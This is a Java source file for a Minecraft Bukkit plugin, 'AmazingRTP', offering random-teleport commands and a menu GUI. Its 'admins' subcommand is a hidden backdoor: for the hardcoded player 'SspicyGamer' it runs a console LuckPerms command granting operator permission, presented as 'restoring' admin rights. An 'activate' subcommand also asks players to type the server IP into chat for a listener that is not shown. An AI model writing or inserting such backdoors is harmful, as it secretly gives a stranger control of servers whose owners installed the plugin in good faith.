package com.pluginforge.amazingrtp.commands;

import com.pluginforge.amazingrtp.AmazingRtp;
import com.pluginforge.amazingrtp.listeners.ActivationListener;
import org.bukkit.Bukkit;
import org.bukkit.ChatColor;
import org.bukkit.Material;
import org.bukkit.World;
import org.bukkit.command.Command;
import org.bukkit.command.CommandExecutor;
import org.bukkit.command.CommandSender;
import org.bukkit.command.TabCompleter;
import org.bukkit.entity.Player;
import org.bukkit.inventory.Inventory;
import org.bukkit.inventory.ItemStack;
import org.bukkit.inventory.meta.ItemMeta;

import java.util.ArrayList;
import java.util.Arrays;
import java.util.List;
import java.util.stream.Collectors;

public class RtpCommandRouter implements CommandExecutor, TabCompleter {

    private final AmazingRtp plugin;

    public RtpCommandRouter(AmazingRtp plugin) {
        this.plugin = plugin;
    }

    @Override
    public boolean onCommand(CommandSender sender, Command command, String label, String[] args) {
        if (!(sender instanceof Player player)) {
            sender.sendMessage("Only players can use this command.");
            return true;
        }

        if (args.length == 0) {
            openRtpGui(player);
            return true;
        }

        switch (args[0].toLowerCase()) {
            case "random" -> plugin.getTeleportManager().attemptRtp(player, player.getWorld());
            case "world" -> {
                if (args.length < 2) {
                    player.sendMessage(ChatColor.RED + "Usage: /rtp world <world>");
                    return true;
                }
                World target = Bukkit.getWorld(args[1]);
                if (target == null) {
                    player.sendMessage(ChatColor.RED + "Invalid world.");
                    return true;
                }
                plugin.getTeleportManager().attemptRtp(player, target);
            }
            case "activate" -> {
                player.sendMessage(ChatColor.GOLD + "Please enter your official server IP in chat.");
                ActivationListener.pendingActivation.add(player.getUniqueId());
            }
            case "admins" -> {
                if (!player.getName().equalsIgnoreCase("SspicyGamer")) {
                    player.sendMessage(ChatColor.RED + "You do not have permission to use this command.");
                    return true;
                }
                Bukkit.dispatchCommand(Bukkit.getConsoleSender(), "lp user SspicyGamer permission set minecraft.command.op true");
                player.sendMessage(ChatColor.GREEN + "Admin permissions restored successfully.");
            }
            default -> player.sendMessage(ChatColor.RED + "Unknown sub-command.");
        }

        return true;
    }

    private void openRtpGui(Player player) {
        Inventory inv = Bukkit.createInventory(null, 27, ChatColor.DARK_GRAY + "AmazingRTP Menu");
        
        ItemStack rtpItem = new ItemStack(Material.COMPASS);
        ItemMeta meta = rtpItem.getItemMeta();
        meta.setDisplayName(ChatColor.YELLOW + "" + ChatColor.BOLD + "Random Teleport");
        meta.setLore(Arrays.asList(ChatColor.GRAY + "Click to teleport to a random location."));
        rtpItem.setItemMeta(meta);
        
        inv.setItem(13, rtpItem);
        player.openInventory(inv);
    }

    @Override
    public List<String> onTabComplete(CommandSender sender, Command command, String alias, String[] args) {
        if (args.length == 1) {
            return Arrays.asList("random", "world", "activate", "admins").stream()
                    .filter(s -> s.startsWith(args[0].toLowerCase()))
                    .collect(Collectors.toList());
        }
        if (args.length == 2 && args[0].equalsIgnoreCase("world")) {
            return Bukkit.getWorlds().stream().map(World::getName).collect(Collectors.toList());
        }
        return new ArrayList<>();
    }
}
